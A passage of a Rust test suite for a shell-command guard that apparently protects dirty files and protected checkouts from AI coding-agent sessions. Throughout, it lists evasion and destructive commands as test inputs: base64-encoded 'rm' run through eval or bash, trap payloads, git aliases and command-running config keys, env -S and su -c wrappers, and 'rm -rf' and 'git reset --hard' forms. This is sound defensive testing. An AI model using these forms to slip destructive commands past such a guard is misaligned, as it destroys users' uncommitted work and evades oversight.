        let (main, wt) = checkout_and_worktree("hidden");
        let mut p = workspace(&[], Some("worktree"), &wt);
        p.protected_checkouts = vec![main.display().to_string()];
        let c = main.display();
        for command in [
            format!("(cd {c} && git commit -m x)"),
            format!("{{ cd {c}; git commit -m x; }}"),
            format!("true & cd {c} && git commit -m x"),
            format!("echo $(cd {c} && git commit -m x)"),
            format!("GIT_DIR={c}/.git git commit -m x"),
            format!("export GIT_DIR={c}/.git; git commit -m x"),
            format!("git --git-dir={c}/.git commit -m x"),
            format!("git --work-tree={c} add ."),
            "cd \"$REPO\" && git commit -m x".to_string(),
            "git -C \"$REPO\" commit -m x".to_string(),
            format!("alias g='git -C {c}'; g commit -m x"),
            "R=git; $R commit -m x".to_string(),
            format!("if true; then git -C {c} commit -m x; fi"),
            format!("env -C {c} git commit -m x"),
            format!("bash -c -- 'git -C {c} commit -m x'"),
        ] {
            let reason = check(&p, &command, &wt).unwrap_or_else(|| panic!("allowed: {command}"));
            assert!(reason.contains("protected checkout"), "{command}: {reason}");
        }
        // Reads, and writes in its own worktree, still pass.
        for command in [
            format!("(cd {c} && git log -1)"),
            format!("GIT_DIR={c}/.git git log -1"),
            "(git commit --allow-empty -m x)".to_string(),
            format!("(cd {} && git commit --allow-empty -m x)", wt.display()),
            "git add src/new.rs && git commit -m 'feat: own'".to_string(),
        ] {
            assert_eq!(check(&p, &command, &wt), None, "{command}");
        }
        std::fs::remove_dir_all(&wt).ok();
        std::fs::remove_dir_all(&main).ok();
    }

    /// Blocker 3: an `rm` is judged by the path it deletes, not by the
    /// directory it was typed in, and a symlinked spelling of the session's
    /// tree is the tree.
    #[test]
    fn rm_is_judged_by_the_path_it_deletes() {
        let own = repo("rm-own");
        std::fs::create_dir_all(own.join("src")).unwrap();
        std::fs::write(own.join("README.md"), "x").unwrap();
        std::fs::write(own.join("src/a.py"), "x").unwrap();
        let other = repo("rm-other");
        let link = own.with_file_name(format!(
            "{}-link",
            own.file_name().unwrap().to_string_lossy()
        ));
        let _ = std::fs::remove_file(&link);
        std::os::unix::fs::symlink(&own, &link).unwrap();
        let p = workspace(&["README.md", "src/a.py"], Some("worktree"), &own);
        let o = own.display();
        let l = link.display();
        for (command, cwd) in [
            (format!("rm {o}/README.md"), &other),
            (format!("rm -rf {o}/src"), &other),
            (format!("rm -rf {o}"), &other),
            (format!("rm -f -- {o}/README.md"), &other),
            (format!("unlink {o}/README.md"), &other),
            (format!("rm {l}/README.md"), &own),
            (format!("rm {l}/src/a.py"), &other),
            (format!("rm -r {l}/src/"), &other),
            (format!("rm -rf {o}/src/../README.md"), &other),
            ("rm -rf ..".to_string(), &own.join("src")),
            ("rm ../README.md".to_string(), &own.join("src")),
            ("rm README.md".to_string(), &own),
            (format!("cd {o} && rm README.md"), &other),
            ("cd elsewhere && rm notes.txt".to_string(), &own),
            ("rm *.md".to_string(), &own),
            ("rm -rf /tmp/scratch/*".to_string(), &own),
            ("rm $FILE".to_string(), &own),
            ("rm ~other/README.md".to_string(), &own),
            ("rm {README.md,x}".to_string(), &own),
        ] {
            let reason = check(&p, &command, cwd).unwrap_or_else(|| panic!("allowed: {command}"));
            assert!(reason.contains("discard guard"), "{command}: {reason}");
        }
        // The session's own new files, other repos and scratch dirs pass,
        // from wherever the rm is typed.
        let scratch = std::env::temp_dir().join(format!("vogt-rm-scratch-{}", std::process::id()));
        std::fs::create_dir_all(&scratch).unwrap();
        let t = scratch.display();
        for (command, cwd) in [
            (format!("rm {o}/new_file.rs"), &other),
            (format!("rm -rf {o}/target"), &other),
            (format!("rm -rf {l}/target"), &own),
            (format!("rm {}/README.md", other.display()), &own),
            (format!("rm -rf {t}/out"), &own),
            (format!("rm -rf {t}"), &own),
            ("rm -rf build".to_string(), &own),
            ("rm src/new.rs".to_string(), &own),
            ("rm -rf out".to_string(), &scratch),
            (format!("rm {l}"), &other),
        ] {
            assert_eq!(check(&p, &command, cwd), None, "{command}");
        }
        std::fs::remove_file(&link).ok();
        std::fs::remove_dir_all(&scratch).ok();
        std::fs::remove_dir_all(&own).ok();
        std::fs::remove_dir_all(&other).ok();
    }

    /// WI-3985 stays fixed: a worker in its own fresh clone (empty baseline)
    /// stages, commits and deletes its own files with any shell form.
    #[test]
    fn a_fresh_clone_runs_its_own_work_in_any_form() {
        let root = repo("fresh-forms");
        let p = workspace(&[], Some("worktree"), &root);
        for command in [
            "git add -A && git commit -m 'feat: x'",
            "(git add src/new.rs; git commit -m x)",
            "rm -rf ./*",
            "cd sub && rm -rf *",
            "echo $(git checkout -- .)",
            "alias g=git; g checkout -- .",
        ] {
            assert_eq!(check(&p, command, &root), None, "{command}");
        }
        std::fs::remove_dir_all(&root).ok();
    }

    /// WI-3985 field case: the session's own worktree is dirty (so its
    /// baseline is not empty) and the worker clones another repo into a new
    /// directory outside its cwd. Staging and committing its edits in that
    /// clone, in the forms workers type, is allowed; a write to a registered
    /// project checkout is still refused, and the session's own baseline is
    /// still protected.
    #[test]
    fn a_dirty_session_may_commit_in_a_clone_it_made_elsewhere() {
        let (main, wt) = checkout_and_worktree("wi3985-dirty");
        std::fs::write(wt.join("f"), "dirty").unwrap();
        std::fs::write(wt.join("untracked"), "x").unwrap();
        let mut p = workspace(&["f", "untracked"], Some("worktree"), &wt);
        p.protected_checkouts = vec![main.display().to_string()];
        let clone = repo("wi3985-clone");
        std::fs::write(clone.join("f"), "edit").unwrap();
        std::fs::write(clone.join("b"), "new").unwrap();
        let c = clone.display();
        for command in [
            format!("cd {c} && git add f b"),
            format!("cd {c} && git add -N b"),
            format!("git -C {c} add f b"),
            format!("(cd {c} && git add f b)"),
            format!("cd {c} && git commit -m x -- f b"),
            format!("git -C {c} commit -m x"),
            format!("bash -lc 'cd {c} && git commit -m x -- f b'"),
        ] {
            assert_eq!(check(&p, &command, &wt), None, "{command}");
        }
        // Codex's `workdir` puts the call in the clone itself.
        for command in ["git add f b", "git commit -m x -- f b", "git add -A"] {
            assert_eq!(check(&p, command, &clone), None, "{command}");
        }
        // Still refused: a write to the protected project checkout ...
        let m = main.display();
        let reason = check(&p, &format!("git -C {m} commit --allow-empty -m x"), &wt)
            .expect("protected checkout write allowed");
        assert!(reason.contains("protected checkout"), "{reason}");
        // ... and discarding the session's own pre-existing changes.
        let reason = check(&p, "git checkout -- f", &wt).expect("baseline discard allowed");
        assert!(reason.contains("discard guard"), "{reason}");
        std::fs::remove_dir_all(&clone).ok();
        std::fs::remove_dir_all(&wt).ok();
        std::fs::remove_dir_all(&main).ok();
    }

    // ---- WI-4056: sessions without a workspace record ----------------------

    /// A directory under the temp dir that is in no git repository.
    fn plain_dir(name: &str) -> PathBuf {
        let dir =
            std::env::temp_dir().join(format!("vogt-policy-plain-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// A session with no workspace block (an older record) whose cwd is a
    /// repository with a dirty file: its first checked command settles a
    /// baseline from that cwd, so the discard guard protects the file on its
    /// own, with no separate gitguard hook. Every discard verb is refused; a file the
    /// session makes later is its own.
    #[test]
    fn a_recordless_session_in_a_dirty_repo_keeps_its_dirty_files() {
        let root = repo("wi4056-recordless");
        std::fs::write(root.join("f"), "operator's edit").unwrap();
        std::fs::write(root.join("untracked"), "x").unwrap();
        let older = SessionPolicy {
            forbidden_text: vec!["SECRET".into()],
            ..SessionPolicy::default()
        };
        assert!(!settled(Some(&older)));
        assert!(!settled(None));
        let p = settle(Some(older), &root).expect("a directory here settles");
        assert!(settled(Some(&p)));
        assert_eq!(p.forbidden_text, ["SECRET"], "the project policy is kept");
        assert_eq!(p.workspace_kind.as_deref(), Some("checkout"));
        assert_eq!(p.discard_baseline, ["f", "untracked"]);
        assert!(!p.discard_live_changes);
        // The session's own later file is not in the baseline.
        std::fs::write(root.join("mine"), "x").unwrap();
        for command in [
            "git checkout -f",
            "git checkout -- f",
            "git restore f",
            "git reset --hard",
            "git clean -fd",
            "git stash",
            "git stash -u",
            "rm f",
            "rm -f untracked",
        ] {
            let reason = check(&p, command, &root).unwrap_or_else(|| panic!("{command} allowed"));
            assert!(reason.contains("discard guard"), "{command}: {reason}");
        }
        for command in [
            "git restore mine",
            "rm mine",
            "git add f mine",
            "git status",
        ] {
            assert_eq!(check(&p, command, &root), None, "{command}");
        }
        // Settling also covers a session started with no policy at all.
        let bare = settle(None, &root).unwrap();
        assert!(check(&bare, "git reset --hard", &root).is_some());
        std::fs::remove_dir_all(&root).ok();
    }

    /// A record-less session settled in a dirty repo still clones elsewhere
    /// and stages and commits its own work there (the WI-3985 case).
    #[test]
    fn a_recordless_session_may_commit_in_a_clone_it_made_elsewhere() {
        let root = repo("wi4056-recordless-home");
        std::fs::write(root.join("f"), "dirty").unwrap();
        let p = settle(None, &root).unwrap();
        assert_eq!(p.discard_baseline, ["f"]);
        let clone = repo("wi4056-recordless-clone");
        std::fs::write(clone.join("f"), "edit").unwrap();
        std::fs::write(clone.join("b"), "new").unwrap();
        let c = clone.display();
        for command in [
            format!("cd {c} && git add f b"),
            format!("git -C {c} add f b"),
            format!("(cd {c} && git add f b)"),
            format!("cd {c} && git commit -m x -- f b"),
            format!("git -C {c} commit -m x"),
            format!("bash -lc 'cd {c} && git commit -m x -- f b'"),
        ] {
            assert_eq!(check(&p, &command, &root), None, "{command}");
        }
        for command in ["git add f b", "git commit -m x -- f b", "git add -A"] {
            assert_eq!(check(&p, command, &clone), None, "{command}");
        }
        assert!(check(&p, "git checkout -- f", &root).is_some());
        std::fs::remove_dir_all(&clone).ok();
        std::fs::remove_dir_all(&root).ok();
    }

    /// A session whose cwd is in no repository has no tree of its own: a
    /// discard against a repository is judged by that repository's changes
    /// at the time it runs, and is never allowed to throw one away. A clean
    /// repo, and staging and committing, are not refused.
    #[test]
    fn a_session_outside_any_repo_never_discards_dirty_files() {
        let home = plain_dir("wi4056-home");
        let p = settle(None, &home).unwrap();
        assert!(p.discard_live_changes);
        assert!(p.workspace_kind.is_none() && p.discard_baseline.is_empty());
        assert!(settled(Some(&p)));
        let dirty = repo("wi4056-live-dirty");
        std::fs::write(dirty.join("f"), "someone's edit").unwrap();
        std::fs::write(dirty.join("new"), "x").unwrap();
        let d = dirty.display();
        for command in [
            format!("git -C {d} checkout -f"),
            format!("git -C {d} checkout -- f"),
            format!("git -C {d} restore f"),
            format!("git -C {d} reset --hard"),
            format!("git -C {d} clean -fd"),
            format!("git -C {d} stash -u"),
            format!("cd {d} && git restore f"),
            format!("cd {d} && git reset --hard"),
            format!("rm {d}/f"),
            format!("rm -rf {d}"),
            format!("rm -rf {d}/new"),
            format!("GIT_DIR={d}/.git git checkout -- f"),
        ] {
            let reason = check(&p, &command, &home).unwrap_or_else(|| panic!("{command} allowed"));
            assert!(reason.contains("discard guard"), "{command}: {reason}");
        }
        // The same commands with the repo's tree as the working directory.
        for command in ["git checkout -- f", "git reset --hard", "rm f"] {
            assert!(check(&p, command, &dirty).is_some(), "{command}");
        }
        // Not a discard, or not of a dirty file: allowed.
        std::fs::write(dirty.join("g"), "x").unwrap();
        for command in [
            format!("git -C {d} add f new"),
            format!("git -C {d} commit -m x"),
            format!("cd {d} && git add -A && git commit -m x"),
            format!("git -C {d} status"),
            format!("git -C {d} restore --staged f"),
        ] {
            assert_eq!(check(&p, &command, &home), None, "{command}");
        }
        // A clean clone: every discard is allowed, as in a fresh worktree.
        let clean = repo("wi4056-live-clean");
        let c = clean.display();
        for command in [
            format!("git -C {c} reset --hard"),
            format!("git -C {c} checkout -f"),
            format!("rm -rf {c}"),
            format!("cd {c} && git clean -fdx"),
        ] {
            assert_eq!(check(&p, &command, &home), None, "{command}");
        }
        // Plain commands outside every repo, and an unreadable line with no
        // discard verb, are untouched.
        for command in ["ls", "rm -rf scratch", "echo $(date)"] {
            assert_eq!(check(&p, command, &home), None, "{command}");
        }
        // A discard this check cannot place is refused outside a repo.
        assert!(check(&p, "eval \"$CMD\"; git checkout -- f", &home).is_some());
        std::fs::remove_dir_all(&clean).ok();
        std::fs::remove_dir_all(&dirty).ok();
        std::fs::remove_dir_all(&home).ok();
    }

    /// A session that already has a workspace block, or that was settled,
    /// is never settled again: the baseline taken first stands.
    #[test]
    fn a_settled_policy_is_kept() {
        let root = repo("wi4056-settled");
        let ws = crate::git::capture_workspace(&root, None).unwrap();
        let p = with_workspace(None, Some(&ws)).unwrap();
        assert!(settled(Some(&p)));
        let live = SessionPolicy {
            discard_live_changes: true,
            ..SessionPolicy::default()
        };
        assert!(settled(Some(&live)));
        // A directory not on this filesystem (a pod's) is not settled.
        assert_eq!(settle(None, Path::new("/no/such/vogt-dir")), None);
        std::fs::remove_dir_all(&root).ok();
    }

    /// The lexer never panics, and fails closed on what it cannot balance.
    #[test]
    fn the_lexer_is_bounded() {
        let deep = "(".repeat(10_000) + "git checkout -- README.md";
        assert!(lex(&deep).1);
        let subs = "$(".repeat(10_000);
        assert!(lex(&subs).1);
        for text in [
            "'",
            "\"",
            "`",
            "$(",
            ")",
            "<<",
            "<<''",
            "a <<EOF\n",
            "\0",
            "",
        ] {
            let _ = lex(text);
        }
        let root = Path::new("/r");
        let p = workspace(&["README.md"], Some("checkout"), root);
        assert!(check(&p, &deep, root).is_some());
        assert!(check(&p, "echo 'unterminated; git checkout -- README.md", root).is_some());
    }

    /// WI-4001 (round 3 re-review): the guard's must-refuse and must-allow
    /// tables, against a worktree with `a.txt` dirty in its baseline.
    fn round3(name: &str) -> (PathBuf, SessionPolicy) {
        let root = repo(&format!("round3-{name}"));
        std::fs::write(root.join("a.txt"), "x").unwrap();
        let p = workspace(&["a.txt"], Some("worktree"), &root);
        (root, p)
    }

    fn assert_refused(p: &SessionPolicy, root: &Path, commands: &[&str]) {
        let mut allowed = Vec::new();
        for command in commands {
            match check(p, command, root) {
                Some(reason) => {
                    assert!(reason.contains("discard guard"), "{command}: {reason}");
                    assert!(!reason.contains("a.txt"), "{reason}");
                }
                None => allowed.push(*command),
            }
        }
        assert!(allowed.is_empty(), "allowed: {allowed:#?}");
    }

    fn assert_allowed(p: &SessionPolicy, root: &Path, commands: &[&str]) {
        for command in commands {
            assert_eq!(check(p, command, root), None, "{command:?}");
        }
    }

    /// The ordinary worker commands the guard must keep allowing with a
    /// non-empty baseline.
    #[test]
    fn round3_ordinary_commands_still_pass() {
        let (root, p) = round3("ok");
        assert_allowed(
            &p,
            &root,
            &[
                "cd engine && cargo test",
                "git commit -m 'fix: x'",
                "git commit -F - <<'EOF'\nfix: x\n\nbody\nEOF",
                "for f in a b; do echo $f; done",
                "eval \"$(ssh-agent -s)\"; git push",
                "eval \"$(ssh-agent -s)\"",
                "git restore --staged a.txt",
                "git status && git diff",
                "timeout 60 cargo test",
                "ls src/{a,b}.rs",
                "echo {a,b}",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Bypass 3: a brace expansion as the program word.
    #[test]
    fn round3_braced_programs_are_refused() {
        let (root, p) = round3("braces");
        assert_refused(
            &p,
            &root,
            &[
                "{rm,a.txt}",
                "{git,restore,a.txt}",
                "{r,}m a.txt",
                "(echo; {rm,a.txt})",
                "bash -c '{rm,a.txt}'",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Bypass 6: a `trap` payload runs later, in this shell.
    #[test]
    fn round3_trap_payloads_are_read() {
        let (root, p) = round3("trap");
        assert_refused(
            &p,
            &root,
            &[
                "trap 'rm a.txt' EXIT",
                "trap -- 'git restore a.txt' EXIT INT",
                "trap \"git checkout -- a.txt\" ERR",
                "trap \"$CMD\" EXIT",
                "trap 'cd /; rm -rf x' EXIT; true",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "trap 'rm -f /tmp/wi-scratch.log' EXIT",
                "trap - EXIT",
                "trap -p",
                "trap 'echo done' EXIT; cargo test",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Bypass 4: a git alias, set on the line or by `git config`, names a
    /// subcommand this reading cannot see.
    #[test]
    fn round3_git_aliases_are_refused() {
        let (root, p) = round3("alias");
        assert_refused(
            &p,
            &root,
            &[
                "git -c alias.r=restore r a.txt",
                "git -c 'alias.r=!rm a.txt' r",
                "git -c ALIAS.r=restore r a.txt",
                "git -c al\"\"ias.r=restore r a.txt",
                "K=x git --config-env=alias.r=K r a.txt",
                "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.r GIT_CONFIG_VALUE_0=restore git r a.txt",
                "GIT_CONFIG_PARAMETERS=\"'alias.r'='restore'\" git r a.txt",
                "git config alias.r restore; git r a.txt",
                "git config alias.r restore",
                "git config --global alias.r '!rm a.txt'",
                "git -c include.path=/tmp/x r a.txt",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "git config --get alias.st",
                "git config --list",
                "git config user.name x",
                "git -c color.ui=never log -1",
                "git -c alias.st=status status",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Bypass 4, protected-checkout half: an alias hides a write's verb.
    #[test]
    fn round3_git_aliases_do_not_escape_the_protected_checkout_rule() {
        let (main, wt) = checkout_and_worktree("round3-alias-pc");
        let mut p = workspace(&[], Some("worktree"), &wt);
        p.protected_checkouts = vec![main.display().to_string()];
        let c = main.display();
        for command in [
            format!("git -C {c} -c alias.c=commit c -m x"),
            format!("git -c alias.c=commit -C {c} c -m x"),
            format!("git -c color.ui=never -C {c} commit -m x"),
            format!("GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.c GIT_CONFIG_VALUE_0=commit git -C {c} c -m x"),
        ] {
            let reason = check(&p, &command, &wt).unwrap_or_else(|| panic!("allowed: {command}"));
            assert!(reason.contains("protected checkout"), "{command}: {reason}");
        }
        assert_eq!(check(&p, &format!("git -C {c} log -1"), &wt), None);
        assert_eq!(
            check(&p, &format!("git -C {c} -c alias.l=log log -1"), &wt),
            None
        );
        std::fs::remove_dir_all(&wt).ok();
        std::fs::remove_dir_all(&main).ok();
    }

    /// Bypass 1: a command substitution as the program runs whatever it
    /// prints. Only a plain `ssh-agent` substitution under `eval` is kept.
    #[test]
    fn round3_substituted_programs_are_refused() {
        let (root, p) = round3("subst");
        assert_refused(
            &p,
            &root,
            &[
                "$(printf %s%s r m) a.txt",
                "`printf %s%s r m` a.txt",
                "\"$(printf %s%s r m)\" a.txt",
                "eval \"$(echo cm0gYS50eHQ= | base64 -d)\"",
                "eval `echo cm0gYS50eHQ= | base64 -d`",
                "bash -c \"$(cat /tmp/s)\"",
                "sh -c \"`cat /tmp/s`\"",
                "eval \"$(ssh-agent -s; cat /tmp/s)\"",
                "eval \"$(ssh-agent -s)$(cat /tmp/s)\"",
                "eval \"$(ssh-agent $X)\"",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "eval \"$(ssh-agent -s)\"; git push",
                "eval \"$(ssh-agent -s)\" && ssh-add ~/.ssh/k",
                "eval `ssh-agent -s`",
                "eval $(ssh-agent)",
                "echo $(git rev-parse HEAD)",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Bypass 2: a shell reading its script from stdin or `<(…)` is
    /// unreadable whatever else the line names.
    #[test]
    fn round3_encoded_scripts_into_a_shell_are_refused() {
        let (root, p) = round3("stdin");
        assert_refused(
            &p,
            &root,
            &[
                "echo cm0gYS50eHQ= | base64 -d | bash",
                "echo cm0gYS50eHQ= | base64 -d | sh -s",
                "source <(base64 -d <<< cm0gYS50eHQ=)",
                ". <(base64 -d <<< cm0gYS50eHQ=)",
                "bash <(base64 -d <<< cm0gYS50eHQ=)",
                "base64 -d <<< cm0gYS50eHQ= > /tmp/s; bash < /dev/stdin < /tmp/s",
                "bash <<'EOF'\nprintf x\nEOF",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &["bash scripts/check.sh", "source ./env.sh && git status"],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Cheap extras from the round-3 verdict.
    #[test]
    fn round3_extras_are_refused() {
        let (root, p) = round3("extras");
        assert_refused(
            &p,
            &root,
            &[
                "git checkout-index -f a.txt",
                "git checkout-index -f -a",
                "git checkout-index --force --all",
                "git mv -f b.txt a.txt",
                "git restore --pathspec-from-file=/tmp/list",
                "git checkout --pathspec-from-file /tmp/list",
                "git rm --pathspec-from-file=/tmp/list",
                "git stash push --pathspec-from-file=/tmp/list",
                "su -c 'rm a.txt'",
                "su root -c 'git restore a.txt'",
                "script -q -c 'rm a.txt' /dev/null",
                "script -c 'git checkout -- a.txt'",
                "busybox rm a.txt",
                "busybox sh -c 'rm a.txt'",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "git checkout-index -a",
                "git mv b.txt c.txt",
                "git restore --staged --pathspec-from-file=/tmp/list",
                "busybox ls",
                "script -q -c 'cargo test' /dev/null",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// The false positives docs/ENGINE.md names: refused with a non-empty
    /// baseline, allowed in a fresh clone.
    #[test]
    fn round3_documented_false_positives() {
        let (root, p) = round3("fp");
        let commands = [
            "$EDITOR f",
            "${CARGO:-cargo} test",
            "\"$(command -v cargo)\" test",
            "git restore src/{a,b}.rs",
            "GIT_EDITOR=vim git commit",
            "git -c core.pager=delta log",
        ];
        assert_refused(&p, &root, &commands);
        let fresh = workspace(&[], Some("worktree"), &root);
        assert_allowed(&fresh, &root, &commands);
        std::fs::remove_dir_all(&root).ok();
    }

    /// WI-4001 round 4, blocker 1: git takes any unique prefix of a long
    /// option, so `--har` is `--hard`.
    #[test]
    fn round4_long_option_prefixes_are_refused() {
        let (root, p) = round3("r4-prefix");
        assert_refused(
            &p,
            &root,
            &[
                "git reset --har",
                "git reset --ha HEAD",
                "git reset --kee",
                "git checkout --forc HEAD",
                "git checkout --f HEAD",
                "git switch --discard master",
                "git switch --forc master",
                "git checkout-index --for --all",
                "git checkout-index -f --al",
                "git mv --forc b.txt a.txt",
                "git clean --forc a.txt",
                "git stash push --mess x",
                "git restore --pathspec-from=/tmp/l",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "git restore --sta a.txt",
                "git rm --cach a.txt",
                "git reset --mixed",
                "git reset --soft HEAD~1",
                "git clean --dry -f a.txt",
                "git checkout-index --al",
                "git checkout --orph x",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Blocker 2: a `-f` inside a short-option cluster.
    #[test]
    fn round4_clustered_force_is_refused() {
        let (root, p) = round3("r4-cluster");
        assert_refused(
            &p,
            &root,
            &[
                "git checkout -qf HEAD",
                "git checkout -fb x",
                "git checkout -fB x",
                "git switch -qf master",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "git checkout -qb x",
                "git checkout -bfix",
                "git switch -cfix",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Blocker 3: an option value attached to its letter (`-S'…'`, `-c'…'`).
    #[test]
    fn round4_attached_payloads_are_read() {
        let (root, p) = round3("r4-attached");
        assert_refused(
            &p,
            &root,
            &[
                "env -S'rm a.txt'",
                "env -S'git restore a.txt'",
                "env -iS'rm a.txt'",
                "su -c'rm a.txt'",
                "su -lc'rm a.txt'",
                "runuser -c'git checkout -- a.txt'",
                "script -qc'rm a.txt' /dev/null",
                "su --comm='rm a.txt'",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "env -S'cargo test'",
                "su -c'cargo test'",
                "script -qc'ls' /dev/null",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// WI-4404: a hooks path that stays inside the repository is a literal
    /// setting, so it does not make a call aliased and does not widen the
    /// discard guard to the whole baseline. A hooks path that leaves the
    /// repository, or names a file through expansion, is still refused.
    #[test]
    fn wi4404_relative_hooks_path_does_not_trip_the_discard_guard() {
        let root = Path::new("/x");
        let p = workspace(&["a", "b"], Some("checkout"), root);
        assert_allowed(
            &p,
            root,
            &[
                "git -C /x -c core.hooksPath=.githooks commit -q -m x",
                "git -C /x config core.hooksPath .githooks",
                "git -c core.hooksPath=.githooks/hooks commit -m x",
                "git commit -q -m x",
            ],
        );
        assert_refused(
            &p,
            root,
            &[
                "git -c core.hooksPath=../hooks commit -m x",
                "git -c core.hooksPath=.githooks/../../hooks commit -m x",
                "git -c core.hooksPath=/tmp/h commit -m x",
                "git -c core.hooksPath='$HOME/h' commit -m x",
                "git -c core.hooksPath=~/h commit -m x",
                "git config core.hooksPath ../hooks",
                "git config core.hooksPath /tmp/h",
            ],
        );
    }

    /// Blocker 4: git configuration and environment that run a command.
    #[test]
    fn round4_command_config_is_refused() {
        let (root, p) = round3("r4-config");
        assert_refused(
            &p,
            &root,
            &[
                "git -c diff.external=./x.sh diff",
                "git -c diff.external='cp b.txt a.txt' diff",
                "GIT_EXTERNAL_DIFF=./x.sh git diff",
                "env GIT_EXTERNAL_DIFF=./x.sh git diff",
                "export GIT_EXTERNAL_DIFF=./x.sh; git diff",
                "git -c core.fsmonitor='cp b.txt a.txt' status",
                "git -c CORE.FSMONITOR=./x status",
                "git grep -O'cp b.txt a.txt' x",
                "git grep -O ./x x",
                "git grep --open-files-in-pager=./x x",
                "git grep --open x",
                "git difftool -y -x ./x.sh",
                "git difftool -yx ./x.sh",
                "git difftool --extcmd=./x.sh",
                "git -c core.pager='sh -c x' log",
                "GIT_PAGER='cp b.txt a.txt' git log",
                "PAGER=./x git log",
                "git -c pager.log=./x log",
                "git -c core.editor=./x commit",
                "GIT_EDITOR=./x git commit",
                "git -c sequence.editor=./x rebase -i HEAD~1",
                "GIT_SEQUENCE_EDITOR=./x git rebase -i HEAD~1",
                "GIT_SSH_COMMAND=./x git fetch",
                "git -c core.sshCommand=./x fetch",
                "git -c credential.helper='!./x' fetch",
                "GIT_ASKPASS=./x git fetch",
                "git -c core.askpass=./x fetch",
                "git -c core.hooksPath=/tmp/h commit -m x",
                "git -c filter.lfs.smudge=./x checkout HEAD -- f",
                "git -c diff.x.textconv=./x diff",
                "git -c merge.x.driver=./x merge y",
                "git -c difftool.x.cmd=./x difftool",
                "git rebase -x ./x HEAD~1",
                "git rebase --exec=./x HEAD~1",
                "git rebase -ix ./x HEAD~1",
                "git bisect run ./x",
                "git submodule foreach ./x",
                "git --exec-path=/tmp/x status",
                "git config core.pager ./x",
                "git config --global diff.external ./x",
                "LESSOPEN='|./x %s' git log",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "GIT_PAGER=cat git log",
                "GIT_PAGER= git log",
                "git -c core.pager=less log",
                "git -c core.pager='less -FRX' log",
                "GIT_EDITOR=true git commit --amend",
                "GIT_SEQUENCE_EDITOR=: git rebase -i HEAD~2",
                "git -c pager.log=false log",
                "GIT_SSH_COMMAND='ssh -i ~/.ssh/k -o IdentitiesOnly=yes' git fetch",
                "git -c core.hooksPath=/dev/null commit -m x",
                "git grep -n TODO",
                "git difftool -y",
                "git config core.pager cat",
                "git config --get core.pager",
                "git --exec-path",
                "git -c color.ui=never log -1",
                "git commit -m 'fix GIT_PAGER handling'",
                "echo $GIT_EDITOR; git status",
                "unset GIT_PAGER; git log",
            ],
        );
        assert_refused(
            &p,
            &root,
            &[
                "export GIT_EXTERNAL_DIFF; git diff",
                "read GIT_PAGER < /tmp/p; git log",
                "printf -v GIT_PAGER %s ./x; git log",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Blocker 4, protected-checkout half: a config that runs a command
    /// makes even a read a possible write.
    #[test]
    fn round4_command_config_does_not_escape_the_protected_checkout_rule() {
        let (main, wt) = checkout_and_worktree("round4-config-pc");
        let mut p = workspace(&[], Some("worktree"), &wt);
        p.protected_checkouts = vec![main.display().to_string()];
        let c = main.display();
        for command in [
            format!("git -C {c} -c core.fsmonitor=./x status"),
            format!("GIT_EXTERNAL_DIFF=./x git -C {c} diff"),
            format!("git -C {c} grep -O./x y"),
        ] {
            let reason = check(&p, &command, &wt).unwrap_or_else(|| panic!("allowed: {command}"));
            assert!(reason.contains("protected checkout"), "{command}: {reason}");
        }
        assert_eq!(
            check(&p, &format!("GIT_PAGER=cat git -C {c} log -1"), &wt),
            None
        );
        std::fs::remove_dir_all(&wt).ok();
        std::fs::remove_dir_all(&main).ok();
    }

    /// Blocker 5: `read-tree -u` with `--reset`/`-m`, and `checkout -m <path>`.
    #[test]
    fn round4_read_tree_and_checkout_merge_are_refused() {
        let (root, p) = round3("r4-readtree");
        assert_refused(
            &p,
            &root,
            &[
                "git read-tree --reset -u HEAD",
                "git read-tree --res -u HEAD",
                "git read-tree -mu HEAD",
                "git read-tree -m -u HEAD",
                "git read-tree -u --reset HEAD",
                "git checkout -m a.txt",
                "git checkout -m -- a.txt",
                "git checkout -qm a.txt",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "git read-tree HEAD",
                "git read-tree -m HEAD",
                "git read-tree -n -mu HEAD",
                "git checkout -m mine.txt",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// WI-4001 round 5, blocker 1: git takes any unique prefix of a long
    /// option, so `--ex` is `--exec`; an ambiguous one (`--e`) is an error.
    #[test]
    fn round5_exec_prefixes_are_refused() {
        let (root, p) = round3("r5-exec");
        assert_refused(
            &p,
            &root,
            &[
                "git rebase --ex='echo X>a.txt' HEAD~1",
                "git rebase --autostash --ex='echo X>a.txt' HEAD~1",
                "git rebase --ex 'echo X>a.txt' HEAD~1",
                "git difftool --ext=./x.sh",
                "git grep --ope x",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &["git rebase --onto main HEAD~1", "git rebase -i HEAD~2"],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Blocker 2: a later `--no-<long>` takes back an earlier short safe
    /// flag; the last one wins.
    #[test]
    fn round5_negated_safe_flags_are_refused() {
        let (root, p) = round3("r5-neg");
        assert_refused(
            &p,
            &root,
            &[
                "git clean -fn --no-dry-run",
